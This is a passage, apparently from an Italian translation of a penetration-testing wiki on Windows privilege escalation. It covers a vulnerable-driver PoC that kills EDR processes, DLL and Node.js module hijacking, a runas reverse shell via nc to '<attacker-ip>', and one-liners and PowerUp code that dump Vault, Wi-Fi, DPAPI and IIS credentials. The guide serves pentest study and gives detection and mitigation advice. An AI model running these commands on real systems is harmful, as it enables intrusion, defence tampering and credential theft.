- **`REG_BINARY`**: per i dati binari di grandi dimensioni, la modalità diretta considera il primo `LONG` in `EntryContext` come dimensione con segno del buffer. Se una precedente lettura di `REG_DWORD` lascia un valore controllato dall'autore dell'attacco **negativo** nello scalare riutilizzato, la query successiva di `REG_BINARY` copia direttamente i byte dell'attaccante negli slot adiacenti dello stack, spesso rappresentando il percorso più semplice per sovrascrivere completamente un puntatore di callback.

Schema di ricerca efficace: **letture eterogenee del registro nella stessa variabile dello stack senza reinizializzarla**. Cerca `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, puntatori `EntryContext` riutilizzati e percorsi di codice in cui la prima lettura del registro determina se ne viene eseguita una seconda.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Abuso dell'assenza di FILE_DEVICE_SECURE_OPEN negli oggetti dispositivo (LPE + neutralizzazione dell'EDR)

Alcuni driver di terze parti firmati creano il proprio oggetto dispositivo con un SDDL rigoroso tramite IoCreateDeviceSecure, ma dimenticano di impostare FILE_DEVICE_SECURE_OPEN in DeviceCharacteristics. Senza questo flag, la DACL sicura non viene applicata quando si apre il dispositivo tramite un percorso contenente un componente aggiuntivo, consentendo a qualsiasi utente senza privilegi di ottenere un handle usando un percorso dello spazio dei nomi come:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aualsiasi
- \\ .\\amsdk\\anyfile (da un caso reale)

Una volta che un utente può aprire il dispositivo, è possibile abusare degli IOCTL privilegiati esposti dal driver per ottenere un'escalation dei privilegi (LPE) e manomettere il sistema. Esempi di funzionalità osservate nel mondo reale:
- Restituire handle con accesso completo a processi arbitrari (furto di token / shell SYSTEM tramite DuplicateTokenEx/CreateProcessAsUser).
- Lettura/scrittura non limitata del disco grezzo (manomissione offline, trucchi di persistenza all'avvio).
- Terminare processi arbitrari, inclusi i processi protetti e quelli leggeri (PP/PPL), consentendo di neutralizzare AV/EDR dallo spazio utente tramite il kernel.

Schema PoC minimo (modalità utente):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Misure di mitigazione per gli sviluppatori
- Impostare sempre FILE_DEVICE_SECURE_OPEN quando si creano oggetti dispositivo che devono essere protetti da una DACL.
- Convalidare il contesto del chiamante per le operazioni privilegiate. Aggiungere controlli PP/PPL prima di consentire la terminazione di processi o la restituzione di handle.
- Limitare gli IOCTL (maschere di accesso, METHOD_*, convalida dell'input) e valutare modelli con broker invece di privilegi diretti nel kernel.

Idee di rilevamento per i responsabili della difesa
- Monitorare le aperture in modalità utente di nomi di dispositivi sospetti (ad es., \\ .\\amsdk*) e sequenze specifiche di IOCTL indicative di abuso.
- Applicare la blocklist Microsoft dei driver vulnerabili (HVCI/WDAC/Smart App Control) e mantenere elenchi di autorizzazione/blocco propri.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>DLL hijacking tramite PATH

Se disponi di **autorizzazioni di scrittura in una cartella presente in PATH** , potresti riuscire a dirottare una DLL caricata da un processo e **innalzare i privilegi**.<sup>[[2]](#references)</sup>

Controlla le autorizzazioni di tutte le cartelle incluse in PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Per ulteriori informazioni su come sfruttare questo controllo:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Hijacking della risoluzione dei moduli di Node.js / Electron tramite `C:\node_modules`

È una variante del **percorso di ricerca non controllato di Windows** che interessa le applicazioni **Node.js** ed **Electron** quando eseguono un'importazione senza percorso, ad esempio `require("foo")`, e il modulo previsto è **assente**.<sup>[[20]](#references)</sup>

Node risolve i pacchetti risalendo l'albero delle directory e controllando le cartelle `node_modules` in ogni directory genitore. In Windows, questa risalita può raggiungere la radice dell'unità, perciò un'applicazione avviata da `C:\Users\Administrator\project\app.js` potrebbe arrivare a cercare in:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Se un **utente con privilegi limitati** può creare `C:\node_modules`, può inserirvi un file `foo.js` (o una cartella di pacchetto) malevolo e attendere che un **processo Node/Electron con privilegi più elevati** tenti di risolvere la dipendenza mancante. Il payload viene eseguito nel contesto di sicurezza del processo vittima, quindi si tratta di una **escalation dei privilegi locali (LPE)** quando il processo bersaglio viene eseguito come amministratore, da un'attività pianificata con privilegi elevati o da un wrapper di servizio, oppure da un'app desktop privilegiata avviata automaticamente.

È particolarmente comune quando:

- una dipendenza è dichiarata in `optionalDependencies`<sup>[[22]](#references)</sup>
- una libreria di terze parti racchiude `require("foo")` in un blocco `try/catch` e prosegue in caso di errore
- un pacchetto è stato rimosso dalle build di produzione, escluso durante il packaging o non è stato installato
- la chiamata vulnerabile a `require()` si trova in profondità nell'albero delle dipendenze, anziché nel codice principale dell'applicazione

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Ricerca di bersagli vulnerabili

Usa **Procmon** per verificare il percorso di risoluzione:<sup>[[23]](#references)</sup>

- Filtra per `Process Name` = eseguibile bersaglio (`node.exe`, l'EXE dell'app Electron o il processo wrapper)
- Filtra per `Path` `contains` `node_modules`
- Concentrati su `NAME NOT FOUND` e sull'apertura riuscita finale in `C:\node_modules`

Schemi utili per la revisione del codice nei file `.asar` estratti o nei sorgenti dell'applicazione:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Sfruttamento

1. Individua il **nome del pacchetto mancante** tramite Procmon o l'analisi del codice sorgente.
2. Crea la directory di ricerca nella radice, se non esiste già:

```powershell
mkdir C:\node_modules
```

3. Inserisci un modulo con il nome esatto previsto:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Avvia l'applicazione vittima. Se l'applicazione tenta `require("foo")` e il modulo legittimo è assente, Node potrebbe caricare `C:\node_modules\foo.js`.

Tra gli esempi reali di moduli facoltativi mancanti che rientrano in questo schema ci sono `bluebird` e `utf-8-validate`, ma la **tecnica** è ciò che si può riutilizzare: individua qualsiasi **importazione senza percorso mancante** che un processo Node/Electron privilegiato in Windows possa risolvere.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Idee per il rilevamento e l'irrigidimento della sicurezza

- Genera un avviso quando un utente crea `C:\node_modules` o vi scrive nuovi file/pacchetti `.js`.
- Cerca i processi ad alta integrità che leggono da `C:\node_modules\*`.
- In produzione, includi tutte le dipendenze di runtime e verifica l’uso di `optionalDependencies`.
- Esamina il codice di terze parti alla ricerca di pattern `try { require("...") } catch {}` silenziosi.
- Disabilita i controlli opzionali, se la libreria lo supporta (ad esempio, alcune installazioni di `ws` possono evitare il controllo legacy di `utf-8-validate` con `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Rete

### <span class="translation-source-anchor" id="shares"></span>Condivisioni

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>file hosts

Verifica la presenza di altri computer noti elencati staticamente nel file hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfacce di rete e DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Porte aperte

Verifica dall’esterno la presenza di **servizi con restrizioni**

```bash
netstat -ano #Opened ports?
```

Per un listener locale, correla il suo PID con il proprietario del processo, il percorso dell’eseguibile e gli eventuali servizi o attività pianificate che lo avviano. Un servizio di controllo remoto può concedere accesso con l’identità del suo utente desktop solo se i controlli di autenticazione e dei comandi lo consentono. Un’applicazione TCP personalizzata eseguita con un account dotato di privilegi superiori è un obiettivo di analisi distinto: il listener e il percorso del binario sono indizi passivi, mentre per valutare una possibile corruzione della memoria autenticata occorre analizzare quel preciso binario e i relativi input raggiungibili. Se una porta esposta sembra appartenere a un processo di sistema, confrontala con [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) prima di attribuire il servizio backend; una regola di inoltro, da sola, non dimostra che la destinazione sia raggiungibile o vulnerabile.

### <span class="translation-source-anchor" id="routing-table"></span>Tabella di routing

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Tabella ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Regole del firewall

[**Consulta questa pagina per i comandi relativi al firewall**](../basic-cmd-for-pentesters.md#firewall) **(elencare le regole, creare regole, disattivare, disattivare...)**

Altri[ comandi per l’enumerazione della rete qui](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Sottosistema Windows per Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Il binario `bash.exe` si trova anche in `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Se ottieni l’accesso come utente root, puoi metterti in ascolto su qualsiasi porta (la prima volta che usi `nc.exe` per ascoltare su una porta, una finestra di dialogo ti chiederà se `nc` deve essere autorizzato dal firewall).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Per avviare facilmente bash come root, puoi provare `--default-user root`

Puoi esplorare il filesystem di `WSL` nella cartella `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Essere `root` in Linux all'interno di WSL non conferisce di per sé i privilegi di amministratore di Windows. Se l'identità Windows corrente può leggere il filesystem di una distribuzione, esamina i file della cronologia della shell (incluso `/root/.bash_history`) per individuare comandi che potrebbero aver registrato credenziali; per ottenere privilegi più elevati serve comunque un account valido con privilegi superiori e un percorso di autenticazione consentito. La struttura `LocalState\rootfs` si applica alle installazioni WSL meno recenti; WSL 2 archivia comunemente la distribuzione in un [disco virtuale `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), quindi individua prima la distribuzione effettiva e il percorso di archiviazione. Evita di stampare i contenuti della cronologia durante l'enumerazione automatizzata.

## <span class="translation-source-anchor" id="windows-credentials"></span>Credenziali di Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Credenziali di Winlogon

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Considera `DefaultUserName` e `DefaultDomainName` come informazioni contestuali dell'account, non come credenziali. Un valore non vuoto di `DefaultPassword` o `AltDefaultPassword` costituisce una scoperta di password in chiaro nel registro. Se `AutoAdminLogon=1` ma non è possibile leggere alcuna password in chiaro, è solo un indizio: [Sysinternals Autologon può archiviare la password come segreto LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), e le normali letture del registro non consentono di stabilire se tale segreto esista o sia recuperabile. Esamina i diritti di accesso e la configurazione effettiva dell'accesso prima di segnalare un'esposizione di credenziali.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Gestione credenziali / Vault di Windows

Da [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows Vault archivia le credenziali utente per server, siti web e altri programmi che **Windows** può usare per **accedere automaticamente come utenti**. A prima vista, potrebbe sembrare che gli utenti possano archiviare credenziali per siti come Facebook, Twitter o Gmail e far sì che i browser accedano automaticamente, ma non funziona così.

Windows Vault archivia le credenziali che Windows può usare per far accedere automaticamente gli utenti, il che significa che qualsiasi **applicazione Windows che necessita di credenziali per accedere a una risorsa** (un server o un sito web) **può usare questa Gestione credenziali** e Windows Vault, servendosi delle credenziali fornite invece di chiedere continuamente agli utenti di inserire nome utente e password.

A meno che le applicazioni non interagiscano con Gestione credenziali, non credo sia possibile per loro usare le credenziali di una determinata risorsa. Quindi, se la tua applicazione vuole usare il vault, dovrebbe in qualche modo **comunicare con Gestione credenziali e richiedere le credenziali per quella risorsa** dal vault di archiviazione predefinito.

Usa `cmdkey` per elencare le credenziali archiviate nel computer.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Puoi quindi usare `runas` con l'opzione `/savecred` per utilizzare le credenziali salvate. L'esempio seguente richiama un file binario remoto tramite una condivisione SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Uso di `runas` con un insieme di credenziali fornito.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Tieni presente che mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), oppure il [modulo Powershell di Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Gestione credenziali

Le moderne applicazioni UWP di Windows, Microsoft Edge e i servizi di sistema moderni archiviano token di autenticazione e password in testo semplice all'interno di `PasswordVault` della Universal Windows Platform (UWP) (esposto anche come `Web Credentials` in `vaultcmd`). Questo spazio di archiviazione è isolato per sessione e può essere decrittato nativamente senza privilegi amministrativi o `SeDebugPrivilege`.

Esegui questo comando PowerShell all'interno della sessione attiva dell'utente per estrarre e decrittare immediatamente tutti i nomi utente e le password in testo semplice archiviati:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

La **Data Protection API (DPAPI)** fornisce un metodo per la crittografia simmetrica dei dati, utilizzato soprattutto nel sistema operativo Windows per la crittografia simmetrica delle chiavi private asimmetriche. Questa crittografia sfrutta un segreto dell'utente o del sistema per contribuire in modo significativo all'entropia.

**DPAPI consente di crittografare le chiavi mediante una chiave simmetrica derivata dai segreti di accesso dell'utente**. Nei casi che coinvolgono la crittografia di sistema, utilizza i segreti di autenticazione del dominio del sistema.

Le chiavi RSA utente crittografate tramite DPAPI sono archiviate nella directory `%APPDATA%\Microsoft\Protect\{SID}`, dove `{SID}` rappresenta l'[identificatore di sicurezza](https://en.wikipedia.org/wiki/Security_Identifier) dell'utente. **La chiave DPAPI, collocata insieme alla chiave master che protegge le chiavi private dell'utente nello stesso file**, è in genere costituita da 64 byte di dati casuali. (È importante notare che l'accesso a questa directory è limitato, impedendo di elencarne il contenuto tramite il comando `dir` in CMD, anche se è possibile farlo tramite PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Per decrittarla, puoi usare il **modulo di mimikatz** `dpapi::masterkey` con gli argomenti appropriati (`/pvk` o `/rpc`).

I **file delle credenziali protetti dalla password master** si trovano di solito in:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Per decrittarli, puoi usare il **modulo di mimikatz** `dpapi::cred` con `/masterkey` appropriato.\
Puoi **estrarre molte** **chiavi master** DPAPI dalla **memoria** con il modulo `sekurlsa::dpapi` (se disponi dei privilegi di root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Credenziali di PowerShell

Le **credenziali di PowerShell** sono spesso utilizzate per attività di **script** e automazione, come metodo pratico per archiviare credenziali crittografate. Le credenziali sono protette tramite **DPAPI**, il che in genere significa che possono essere decrittate solo dallo stesso utente sullo stesso computer in cui sono state create.

Una credenziale esportata può avere un nome di file arbitrario o un percorso `.xml`. Quando uno script o un inventario di file ne segnala una, individua la directory effettiva del profilo dell'account invece di presumere che sia `C:\Users`: [Windows può collocare i profili altrove](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Un file leggibile è solo un indizio; [Windows `Export-Clixml` associa una credenziale crittografata all'utente e al computer che l'hanno esportata](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), e qualsiasi account recuperato deve disporre separatamente dei diritti validi sul servizio previsto. Esamina prima i percorsi e gli ACL, senza mostrare valori crittografati o in testo semplice durante la normale enumerazione.

Per **decrittare** una credenziale PS dal file che la contiene, puoi eseguire:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Connessioni RDP salvate

Puoi trovarle in `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
e in `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Comandi eseguiti di recente

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Gestione credenziali di Desktop remoto**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Usa il modulo `dpapi::rdg` di **Mimikatz** con la `/masterkey` appropriata per **decrittografare qualsiasi file .rdg**\
Puoi **estrarre molte chiavi master DPAPI** dalla memoria con il modulo `sekurlsa::dpapi` di Mimikatz

**mRemoteNG usa un archivio di connessioni diverso.** Esamina i file XML leggibili in `%APPDATA%\mRemoteNG` e nelle cartelle Documenti dell'utente, inclusi i file con nomi comuni come `config.xml`. Individua lo schema delle connessioni e gli attributi `Password` crittografati prima di considerare un file XML come una possibile fonte di credenziali. Il valore memorizzato non è una password DPAPI/RDCMan; il recupero dipende dalle impostazioni di crittografia del file e dall'eventuale uso di una password master personalizzata. Evita di visualizzare i valori crittografati durante un'enumerazione estesa.

**Le esportazioni dei profili di Remote Desktop Plus** possono essere leggibili anche nelle directory dell'utente o in una cartella di amministrazione condivisa. Un'esportazione legacy `profiles.xml` contiene voci `Data/Profile` con elementi `ProfileName`, `Password` e `Secure`. Considera un elemento password non vuoto come una possibile fonte di credenziali, senza visualizzarlo né presumere che sia in testo semplice: [la documentazione del produttore](https://www.donkz.nl/) indica che la protezione del profilo può essere associata all'account e al computer che lo hanno creato, oppure configurata in modo meno rigoroso. Verifica l'origine del file e le condizioni di recupero prima di farvi affidamento.

### <span class="translation-source-anchor" id="sticky-notes"></span>Note adesive

Spesso le persone usano l'app Sticky Notes sulle workstation Windows per **salvare password** e altre informazioni, senza rendersi conto che si tratta di un file di database. Questo file si trova in `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` e vale sempre la pena cercarlo ed esaminarlo.

A volte le persone salvano password e altre informazioni nelle app per note adesive. L'app Sticky Notes distribuita da Microsoft memorizza comunemente le note in `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; le app meno recenti o diverse possono usare altri archivi nel profilo utente, incluso LevelDB. Individua l'app installata e il formato di archiviazione prima di considerare l'assenza di un file SQLite come prova che non ci siano note.

Se Sticky Notes usa la registrazione write-ahead di SQLite, una copia del solo `plum.sqlite` potrebbe non includere le note confermate di recente. Conserva il corrispondente `plum.sqlite-wal` insieme a una copia coerente del database e includi `plum.sqlite-shm` se disponibile; l'indice nella memoria condivisa può essere ricostruito, ma il WAL fa parte dello stato persistente del database. Consulta [la documentazione WAL di SQLite](https://www.sqlite.org/wal.html). Una nota che contiene il nome di un account o una password è solo un indizio relativo a credenziali: verifica separatamente l’account, gli accessi consentiti e l’eventuale riutilizzo della password. Un record crittografato di un gestore di password richiede inoltre la chiave di decrittazione effettiva e un’interpretazione specifica dell’applicazione prima di poter dimostrare l’accesso con privilegi superiori.

### AppCmd.exe

**Nota: per recuperare le password da AppCmd.exe, devi essere Amministratore ed eseguirlo con un livello di integrità elevato.**\
**AppCmd.exe** si trova nella directory `%systemroot%\system32\inetsrv\`.\
Se questo file esiste, è possibile che siano state configurate alcune **credenziali** e che possano essere **recuperate**.

Questo codice è stato estratto da [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Verifica se `C:\Windows\CCM\SCClient.exe` esiste.\
Gli installatori vengono **eseguiti con privilegi SYSTEM** e molti sono vulnerabili al **DLL sideloading (informazioni da** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>File e registro (credenziali)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Artefatti di credenziali nel registro degli strumenti di supporto

Alcune installazioni meno recenti di supporto remoto conservano nomi di valori correlati alle password in chiavi di registro fisse dell’applicazione. Ad esempio, secondo la [spiegazione del produttore sulle chiavi di registro](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), nelle versioni precedenti alla 9 il valore `SecurityPasswordAES` di TeamViewer indicava una password di sessione statica configurata. Un indicatore nel nome di un valore è solo un indizio da verificare: controlla la versione installata, i dati del valore leggibili, il formato e il comportamento di autenticazione corrente prima di valutare quella credenziale. Per passare da una password di supporto remoto a un account Windows con privilegi superiori occorre inoltre verificare che la password sia effettivamente riutilizzata e che si disponga dell’autorizzazione per quell’account. Non includere testo cifrato né password recuperate nei risultati delle normali enumerazioni.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Fogli di calcolo condivisi con fogli protetti

Se si sospetta che una cartella di lavoro condivisa e leggibile contenga dati di account, distingui la **crittografia del file** dalla protezione del foglio di lavoro o dalle colonne nascoste. [Microsoft afferma](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) che la protezione del foglio di lavoro controlla le modifiche e non è una funzionalità di sicurezza; da sola non dimostra che il contenuto della cartella di lavoro sia crittografato. Esamina solo i file pertinenti e per i quali sei autorizzato, ed evita di stampare possibili segreti durante un’enumerazione estesa. Un percorso `.xlsx` leggibile, un foglio protetto o una colonna nascosta, da soli, non dimostrano che esistano credenziali né che un account disponga di privilegi superiori; verifica separatamente i dati effettivi e i diritti correnti dell’account.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Patch delle modifiche conservate dal server CI

Un server CI può conservare le modifiche al codice sorgente inviate nella propria directory dei dati anche al termine della compilazione. [TeamCity documenta](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` come posizione di archiviazione delle modifiche inviate tramite esecuzione remota; la directory dei dati può essere configurata e non si trova necessariamente in `ProgramData`. Una patch leggibile può conservare riferimenti rimossi o aggiunti a un file di credenziali, a una chiave di crittografia o a uno script che usa entrambi. Ad esempio, un flusso di lavoro PowerShell `ConvertTo-SecureString -Key` richiede sia la chiave AES sia la stringa crittografata; [Microsoft documenta](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) che la chiave viene fornita separatamente. Esamina prima solo i nomi delle patch accessibili, quindi controlla i contenuti pertinenti nel rispetto delle autorizzazioni, senza stampare segreti nell'output delle enumerazioni di routine. Un percorso di patch, un valore crittografato o un riferimento a una chiave, da soli, non dimostrano l'esistenza di credenziali valide né l'accesso a privilegi superiori. Limita le ACL delle directory dei dati ed evita di includere segreti nelle modifiche di compilazione.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Rotazione personalizzata delle password degli amministratori locali

